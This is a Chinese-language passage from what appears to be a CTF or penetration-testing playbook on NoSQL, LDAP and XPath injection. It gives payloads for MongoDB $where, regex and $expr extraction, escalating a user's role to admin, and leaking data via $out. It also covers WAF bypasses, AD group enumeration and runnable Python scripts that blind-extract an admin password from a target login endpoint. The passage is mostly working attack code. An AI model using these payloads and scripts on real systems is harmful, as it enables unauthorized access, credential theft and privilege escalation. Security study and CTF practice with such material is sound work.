**目的**：布尔通道被封（响应无差异、被 WAF 按内容拦）时，用时间或报错把数据带出来。
**命令**

```javascript
// 先判 sleep 是否可用
{"$where": "sleep(1) || true"}
// 不可用则忙等；延时按命中文档数累加，所以先用 true 量基线
{"$where": "function(){ if(this.p.charCodeAt(0)>96){ var t=Date.now(); while(Date.now()-t<1200){} } return true; }"}
// 报错带值（最短路径）
{"$where": "if(this.p){ throw new Error(this.p) }; true"}
```

```bash
# 时间判据：连打 10 次，取 P50 与 P95，阈值 = P95 + 300ms
for i in $(seq 10); do curl -s -o /dev/null -w '%{time_total}\n' -X POST \
  -H 'Content-Type: application/json' -d '{"$where":"true"}' http://T/api/q; done | sort -n
```

**失败分支**
- `sleep` 报 `ReferenceError`：正常，用忙等；忙等仍无延迟说明 `$where` 根本没执行（JS 关或条件提前短路）。
- 延迟随结果条数线性增长而不是固定值：这是「按文档执行」的正常表现，判据要改成「延迟 > N × 阈值」。
- `throw` 的文本被应用吞掉（统一 500 页）：看 `E11000 duplicate key` 这类驱动层错误，或改用布尔通道。
- 时间通道噪声大于信号：放弃它，改用「结果条数」这种离散判据。

### Step 6：提权、外带与复验

**目的**：从「能读」升级到「能改/能拿 flag」，并把结论固化下来。
**命令**

```javascript
// MongoDB：更新注入改角色（走 update/findOneAndUpdate 的第二个参数）
{"$set": {"role": "admin"}}
{"$rename": {"password": "password_bak"}}     // 让登录读到 null
// 管道外带（需 aggregate 入口）
{"$unionWith": {"coll": "users"}}
{"$out": "public_leak"}
```

```bash
# LDAP：确认提权后的组关系
ldapsearch -x -H ldap://T -D "$DN" -w "$PW" -b "$BASE" \
  '(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=corp,DC=local)' dn
# XPath：确认取到的是目标记录（而不是第一条）
curl -s -G "http://T/search" --data-urlencode "q=' or count((//user)[1]/password)>0 or ''='"
```

**失败分支**
- `$set` 后功能不变：读的是会话/缓存，重新登录或换接口读。
- `Cannot apply $rename modifier`：驱动把第二参数当替换文档，补 `$set` 外壳。
- `$out` 报权限：账号只有 `read`，退 `$lookup`/`$unionWith` 关联取数。
- LDAP 位测试报 `unsupported matching rule`：服务端不认该 OID（常见于非 AD 的 LDAP），改用等值比较 `userAccountControl=512`。
- 复验失败（结果不稳定）：把「成功」定义成 3 次一致，而不是一次命中。

## 常见变体与绕过

### 变体 1：参数污染换入口（HPP）

同名参数重复时，不同栈取值不同：Node 的 `qs` 把 `id=1&id=2` 变成数组（驱动转 `$in`），PHP 取最后一个，Java 的 Servlet 取第一个。三个位置都试一遍：`id=1&id=2`、`id[]=1&id[]=2`、`id[$in][]=1`。命中特征是「返回条数 = 参数个数」。

### 变体 2：`$` 被 WAF 过滤

JSON 的字符串里 `\u0024ne` 解析后就是 `$ne`，WAF 若只做字面匹配 `$` 就漏；同理 `\u0024where`。另外 `%24`（URL 编码）、`$` 前后插空注释（JSON 不允许注释，此路不通）、把键名拆成 `{"$"+"ne":...}`（需要服务端拼键，罕见）。实测顺序：`\u0024` → `%24` → 直接 `$`。

### 变体 3：类型强制与 ObjectId 混淆

`{"$gt": ""}` 只比字符串；数字字段用 `{"$gt": 0}`。`ObjectId(req.query.id)` 会把对象直接抛 `CastError`，但很多实现只对字符串做转换，`{"$ne": null}` 仍能过。`{"_id":{"$oid":"..."}}` 是 Extended JSON 表示，HTTP 层一般收裸 24 位 hex。

### 变体 4：`$where` → `$expr` → `$function` 三级降级

`$where` 被 `--noscripting` 关掉后，先试 `$expr`（纯表达式，不需要 JS），再试 `$function`（4.4+，需要 JS 开）。三级都试一遍能把「服务端 JS 是否开启」和「版本」同时推断出来。

### 变体 5：`$regex` 被转义

后端用 `escapeRegExp` 把 `^`、`[`、`(` 都转义了：改用 `$where` 的 `charCodeAt`，或 `$expr` + `$substrBytes` 做字典序比较（`{"$expr":{"$lt":[{"$substrBytes":["$p",0,1]},"b"]}}`）。这两条都不依赖正则引擎。

### 变体 6：数组注入到 `$in`

`{"id": ["1","2","3"]}` 等价 `$in`；配合 `$regex` 可以一次提交多个候选（`{"u":{"$in":["admin","root"]}}`）。反过来，`{"$in":[{"$regex":"^a"}]}` 这种嵌套在部分驱动里被拒，别浪费时间。

### 变体 7：LDAP 转义不全的三种子形态

漏 `*` → presence 通配；漏 `(`/`)` → 结构注入；漏 `\` → 可以构造 `\5c2a` 这类二次解码绕过（应用先解一层，过滤器再解一层）。先用 `*` 与 `\2a` 的差异判定属于哪一种，再决定用 presence 还是结构注入。

### 变体 8：LDAP 的 bind 与 search 两种语义

认证若是「search 出 DN 再 bind」，过滤器注入只能换用户，密码仍要对；若是「用过滤器查 `(userPassword=P)` 并看是否命中」，注入可直接绕过。判据：用错的密码 + `*` 用户名试一次，成功则是后者。

### 变体 9：AD 位测试与链式匹配

`(userAccountControl:1.2.840.113556.1.4.803:=2)` 精确筛「已禁用账户」，`:=65536` 筛「密码永不过期」，`(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,...)` 递归判组。这些 OID 只在 AD 上有效，是区分目录实现的硬指纹。

### 变体 10：XPath 位置谓词的全局 vs 局部

`(//user)[1]` 是全局第一条，`//user[1]` 是每个父节点下的第一条。盲注里取「目标用户的密码」必须用前者，用后者会永远取到第一个用户，表现为「猜出来的值所有用户都一样」。

### 变体 11：XPath 2.0 的函数面

Saxon/Xalan 的 XPath 2.0 提供 `matches()`、`ends-with()`、`lower-case()`、`string-join()`，以及 `doc()` / `unparsed-text()`（可读文件、可 SSRF）。报错码 `XPST0003`（语法）与 `FODC0002`（取资源失败）能直接告诉你 `doc()` 是否可用。

### 变体 12：其它 NoSQL 面

CouchDB 的 `_all_docs` / `_find`（selector 直通 JSON）、Elasticsearch 的 `query_string`（`q=` 里可注入 Lucene 语法）、Solr 的 `fq`/`q` 参数都是同族问题，但语法各不相同，遇到时按「先找 selector 位置、再判是否直通」的流程走。浏览器侧的 GraphQL 透传（filter 参数直接进 resolver 的查询）也常把 Mongo 操作符带进来。

## 工具与脚本模板

| 工具 | 版本 / 形态 | 用途 | 备注 |
| --- | --- | --- | --- |
| `curl` | 8.x | 手工探针 | 用 `--data-urlencode` 避免 `$` 被本地 shell 吃掉 |
| `python3` + `requests` | 3.11+ / 2.32.x | 盲注脚本 | `json=` 参数负责序列化，别手拼字符串 |
| `mongosh` | 2.x | 落地后枚举 | `db.getCollectionNames()`、`db.version()`、`db.runCommand({listCollections:1})` |
| `NoSQLMap` | GitHub 开源 | 批量扫 Mongo/Couch | 只作参考，payload 不如手写准 |
| `ldapsearch` | openldap-clients 2.5+ | 验证过滤器、拉属性 | `-x` 简单绑定，`-ZZ` 强制 TLS |
| `ldapwhoami` | openldap-clients | 验证 bind 是否成功 | `-D` + `-w` 组合 |
| `ldapdomaindump` | Python 包 | 域信息批量导出 | 需要有效凭据 |
| `windapsearch` | GitHub 开源 | AD 枚举（用户/组/委派） | 只用 LDAP 协议 |
| `Apache Directory Studio` | 2.0.x | 过滤器调试 | 有语法高亮与实时校验，算括号很好用 |
| `jq` | 1.7+ | JSON 响应裁剪 | 判据只看关键字段，别整页 diff |
| `xmllint` | libxml2 2.10+ | XPath 本地验证 | `--xpath` 参数可离线试谓词 |
| `Burp Suite` / `Caido` | 2024+ | 重放与编码 | Repeater 里存三套 payload 做对照 |
| `ffuf` | 2.x | 参数名 fuzz | 找 `sort`/`filter`/`where` 这类骨架参数 |

### 离线构造器（只读、不联网，可直接运行）

```python
#!/usr/bin/env python3
"""载荷构造与括号校验：RFC 4515 转义、LDAP 净括号、XPath 谓词、Mongo 操作符。
只做本地字符串运算，不联网、不写目标主机。"""
import json

LDAP_ESC = {"\\": "\\5c", "*": "\\2a", "(": "\\28", ")": "\\29", "\x00": "\\00"}


def ldap_escape(value: str) -> str:
    """按 RFC 4515 §3 转义：*, (, ), \\, NUL 强制 \\HH；非 ASCII 按 UTF-8 每字节转义。"""
    out = []
    for ch in value:
        if ch in LDAP_ESC:
            out.append(LDAP_ESC[ch])
        elif ord(ch) > 0x7F:
            out.extend("\\%02x" % b for b in ch.encode("utf-8"))
        else:
            out.append(ch)
    return "".join(out)


def net_parens(s: str) -> int:
    """净括号数：>0 表示有未闭合的左括号。用于判断注入串是否会打断过滤器。"""
    return s.count("(") - s.count(")")


def ldap_payloads(user_garbage: str = "") -> dict:
    """三种常见构造的净括号与最终过滤器形态。"""
    tmpl = "(&(uid={u})(userPassword={p}))"
    cases = {
        "presence": "*",
        "structure-tolerated": "*)(uid=*))(|(uid=*",
        "detect-bracket": user_garbage or ")(&",
    }
    return {
        name: {
            "inject": val,
            "net_parens": net_parens(val),
            "filter": tmpl.format(u=val, p="x"),
        }
        for name, val in cases.items()
    }


def xpath_predicates(col: str = "//user[1]/password") -> list:
    """XPath 1.0 布尔化谓词（尾部 or ''=' 用于吃掉剩余的 and 条件）。"""
    return [
        "' or 1=1 or ''='",
        f"' or string-length({col})=32 or ''='",
        f"' or substring({col},1,1)='a' or ''='",
        f"' or count(//user)>5 or ''='",
        f"' or contains({col},'flag') or ''='",
    ]


def mongo_payloads(field: str = "password") -> dict:
    """四类 payload 的请求体形态。"""
    return {
        "bypass-ne": {field: {"$ne": None}},
        "bypass-gt": {field: {"$gt": ""}},
        "regex-prefix": {field: {"$regex": "^a"}},
        "where-js": {"$where": f"this.{field}.charCodeAt(0) > 96"},
        "expr-substr": {"$expr": {"$eq": [{"$substrBytes": [f"${field}", 0, 1]}, "a"]}},
    }


if __name__ == "__main__":
    print("== RFC 4515 ==")
    for raw in ["a*b", "x)(uid=*", "p@ss\\word", "ä"]:
        print(f"  {raw!r:16} -> {ldap_escape(raw)}")
    print("== LDAP 构造 ==")
    for name, info in ldap_payloads().items():
        print(f"  {name:22} net={info['net_parens']:+d}  {info['filter']}")
    print("== XPath 谓词 ==")
    for p in xpath_predicates():
        print(f"  {p}")
    print("== Mongo 请求体 ==")
    for name, body in mongo_payloads().items():
        print(f"  {name:14} {json.dumps(body, ensure_ascii=False)}")
```

### 二分盲注脚本（MongoDB `$where`）

```python
#!/usr/bin/env python3
"""字符码二分：每字符约 7 次请求。需要服务端 JS（$where）可用。"""
import json
import sys
import requests

BASE = "http://target/api/login"
FIELD = "password"
USER = "admin"
S = requests.Session()


def hit(expr: str, user: str = USER) -> bool:
    body = {"username": user, "$where": expr}          # $where 必须是顶层键
    r = S.post(BASE, data=json.dumps(body),
               headers={"Content-Type": "application/json"}, timeout=10)
    return r.status_code == 200 and '"token"' in r.text  # 按实际响应改判据


def pick_char(idx: int, lo: int = 0x20, hi: int = 0x7E) -> str:
    while lo < hi:
        mid = (lo + hi) // 2
        if hit(f"this.{FIELD}.charCodeAt({idx}) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main(maxlen: int = 48) -> None:
    if not hit("1==1"):
        sys.exit("$where 不可用：改走 $regex 前缀或 $expr")

    out = ""
    for i in range(maxlen):
        ch = pick_char(i)
        if not 0x21 <= ord(ch) <= 0x7E:                # 越界说明到底了
            break
        out += ch
        print(f"\r{out}", end="", flush=True)
    print(f"\nresult: {out}")


if __name__ == "__main__":
    main()
```

### 正则前缀盲注脚本（`$regex`，`$where` 关闭时）

```python
#!/usr/bin/env python3
"""前缀枚举：先按 hex/小写假设，命中一个字符再前进。适合 $where 被禁的环境。"""
import re
import sys
import requests

BASE = "http://target/api/user"
ALPHABET = "0123456789abcdef" + "ABCDEF-"      # 先小集合，命中不了再扩
S = requests.Session()


def hit(prefix: str) -> bool:
    params = {"username": "admin", "password[$regex]": "^" + re.escape(prefix)}
    r = S.get(BASE, params=params, timeout=10)
    return r.status_code == 200 and '"username"' in r.text


def main(maxlen: int = 64) -> None:
    if not hit(""):                            # 空前缀是基线，必须命中
        sys.exit("基线不命中：检查判据或 ^ 是否被过滤")

    out = ""
    for _ in range(maxlen):
        for ch in ALPHABET:
            if hit(out + ch):
                out += ch
                print(f"\r{out}", end="", flush=True)
                break
        else:
            break                              # 无字符命中即结束
    print(f"\nresult: {out}")


if __name__ == "__main__":
    main()
```

### 时间盲注骨架（`sleep` 不可用时）

```python
#!/usr/bin/env python3
"""忙等时间盲注：命中才烧时间；延迟随命中文档数累加，先量基线再定阈值。"""
import statistics
import time

import requests

BASE = "http://target/api/q"
S = requests.Session()


def timed(expr: str, ms: int = 1200, repeat: int = 3) -> float:
    body = {"$where": (
        "function(){ if(%s){ var t=Date.now(); while(Date.now()-t<%d){} } return true; }"
        % (expr, ms)
    )}
    samples = []
    for _ in range(repeat):
        t0 = time.perf_counter()
        S.post(BASE, json=body, timeout=ms / 1000 + 10)
        samples.append(time.perf_counter() - t0)
    return statistics.median(samples)


if __name__ == "__main__":
    base = timed("false")                       # 不命中的基线
    print(f"baseline={base:.3f}s")
    for expr in ["this.p.charCodeAt(0)==0x66", "this.p.charCodeAt(0)==0x7a"]:
        print(f"{expr:34} -> {timed(expr):.3f}s")
```

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 发 `{"u":"$ne"}` 完全没反应 | 操作符是字符串，不是对象 | 发 `{"u":{"$ne":null}}`，看结果条数是否变 |
| `$regex` 每个字符都"命中" | 少了 `^`，变成包含匹配 | 先测 `^$`（空串）应为假，再测 `^a` |
| `?a[$ne]=1` 在 Express 5 上无效 | 默认 `query parser` 从 `extended` 改为 `simple` | 换 JSON body；或看响应里是否原样出现 `$ne` |
| 注入后 0 命中但无报错 | 类型不匹配（数字字段用了 `$gt: ""`） | 用 `$type` 确认字段类型，改 `$gt: 0` |
| `{"$where":"..."}` 报 `$where is not allowed` | `--noscripting` 或 `javascriptEnabled:false` | 发 `{"$where":"1==1"}` 复验；改走 `$expr` |
| `sleep` 报 `ReferenceError` | 服务端 JS 未暴露 `sleep` | 改用 `Date.now()` 忙等，见脚本 |
| 时间盲注"延迟不稳定" | 延时按命中文档数累加 | 先 `{"$where":"true"}` 量 N 条的总延迟，再算单条 |
| LDAP 报 `error code 2` | 括号被打断，整体不是合法过滤器 | 用构造器算净括号；先用 `*` 只做 presence |
| LDAP 报 `error code 49` | 语法正确但凭据不成立 | 说明注入点在密码而非用户名，换位置 |
| `userPassword` 猜出来是 `{SSHA}...` | OpenLDAP 存哈希，前缀无意义 | 改打 `description`/`info`，或直接比对整串 |
| XPath 用 `' or '1'='1` 打不动 | `and` 优先级高于 `or`，尾部条件仍在生效 | 换 `' or 1=1 or ''='` |
| XPath 盲注所有用户结果相同 | 用了 `//user[1]`（局部）而非 `(//user)[1]`（全局） | 加括号重测，或用 `position()=2` 对比 |
| AD 里 `objectClass=user` 命中一堆计算机 | computer 继承自 user | 加 `objectCategory=person` |
| `memberOf` 过滤器报错 | 该实现不把 `memberOf` 当可过滤属性 | `ldapsearch` 手测一条，失败改 `1.2.840.113556.1.4.1941` 链式匹配 |

## 进阶方向

- **请求数压缩**：`$expr` + `$substrBytes` 把「逐字符盲注」变成「一次比一段」，配合二分能把每字符成本从 7 次压到 1 次量级；LDAP 侧则用 `(|(a=x*)(a=y*))` 一次判多个前缀。
- **通道优先级**：报错 > 布尔 > 时间。报错通道最便宜，先用 `throw` 或 `E11000` 试一次，能出值就别写盲注脚本。
- **服务端 JS 的体系化探测**：`$where` → `$function` → `$accumulator` 三级探，能把 `javascriptEnabled` 与版本同时定下来；再把结果写进题解的「环境画像」，后续步骤都会受益。
- **LDAP 到域渗透**：位测试（`userAccountControl`）、链式匹配（`memberOf`）、`objectSid`/`sIDHistory` 三件套能直接把「能读属性」升级成「找到高权限账户」；配合 JNDI 回连则是另一条链（见 `knowledge/web-jndi-injection-deep.md`）。
- **XPath 到文件读**：XPath 2.0 的 `doc()` / `unparsed-text()` 与 XSLT 扩展函数是两条不同的读文件路径，前者只读、后者可能 RCE，判断引擎比写 payload 更重要。
- **解析器差异**：同一个 payload 在不同语言/版本下的行为差异（Express 4 vs 5、Mongoose 5 vs 6+、Java 的 `InitialDirContext` vs PHP 的 `ldap_search`）是这类题的核心变量，值得单独维护一张对照表。

## 参考来源

- [RFC 4515 — LDAP: String Representation of Search Filters](https://www.rfc-editor.org/rfc/rfc4515.html)（访问于 2026-12-14）
- [RFC 4511 — LDAP: The Protocol（过滤器与错误码定义）](https://www.rfc-editor.org/rfc/rfc4511.html)（访问于 2026-12-14）
- [MongoDB Manual — `$where` 查询谓词](https://www.mongodb.com/docs/manual/reference/operator/query/where/)（访问于 2026-12-14）
- [MongoDB Manual — Query and Projection Operators](https://www.mongodb.com/docs/manual/reference/operator/query/)（访问于 2026-12-14）
- [MongoDB Manual — Server-side JavaScript（`javascriptEnabled` 与 `--noscripting`）](https://www.mongodb.com/docs/manual/core/server-side-javascript/)（访问于 2026-12-14）
- [OWASP WSTG — Web Application Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)（访问于 2026-12-14）
- [W3C — XML Path Language (XPath) 1.0](https://www.w3.org/TR/1999/REC-xpath-19991116/)（访问于 2026-12-14）
- [W3C — XPath and XQuery Functions and Operators 3.1](https://www.w3.org/TR/xpath-functions-31/)（访问于 2026-12-14）
- [Microsoft Learn — Search Filter Syntax（AD 过滤器与匹配规则）](https://learn.microsoft.com/en-us/windows/win32/adsi/search-filter-syntax)（访问于 2026-12-14）
- [Express — Migrating to Express 5（`query parser` 默认值变更）](https://expressjs.com/en/guide/migrating-5.html)（访问于 2026-12-14）
- [Mongoose — Migrating to Mongoose 6（`sanitizeFilter`）](https://mongoosejs.com/docs/migrating_to_6.html)（访问于 2026-12-14）
